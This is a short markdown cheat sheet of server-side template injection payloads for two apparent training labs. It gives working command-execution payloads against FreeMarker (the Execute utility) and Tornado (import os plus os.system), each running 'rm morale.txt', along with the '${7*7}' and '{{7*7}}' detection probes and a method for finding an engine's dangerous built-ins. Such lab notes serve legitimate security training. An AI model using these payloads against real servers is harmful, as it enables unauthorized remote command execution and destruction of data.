# Server-side template injection

## Payloads

| Lab | Context / sink | Payload | Why it works |
|-----|----------------|---------|--------------|
| SSTI using documentation | product "Template" field (FreeMarker) | `${"freemarker.template.utility.Execute"?new()("rm morale.txt")}` | FreeMarker's documented `Execute` utility runs OS commands; the field is rendered server-side |
| SSTI in an unknown language with a documented exploit | `blog-post-author-display` param (Tornado/Python) | `user.first_name}}{%25import os%25}{{os.system('rm morale.txt')` | Probe fuzzes which engine; Tornado syntax `{% import os %}{{os.system()}}` runs the command (`%25` = URL-encoded `%`) |

## Notes

- Detect first: `${7*7}` (or `{{7*7}}`) rendering `49` confirms SSTI and hints the engine.
- Identify the engine, then read its docs for a built-in that reaches code/OS (here FreeMarker's `Execute`).
- `?new()` instantiates the utility class; the string arg is the shell command.
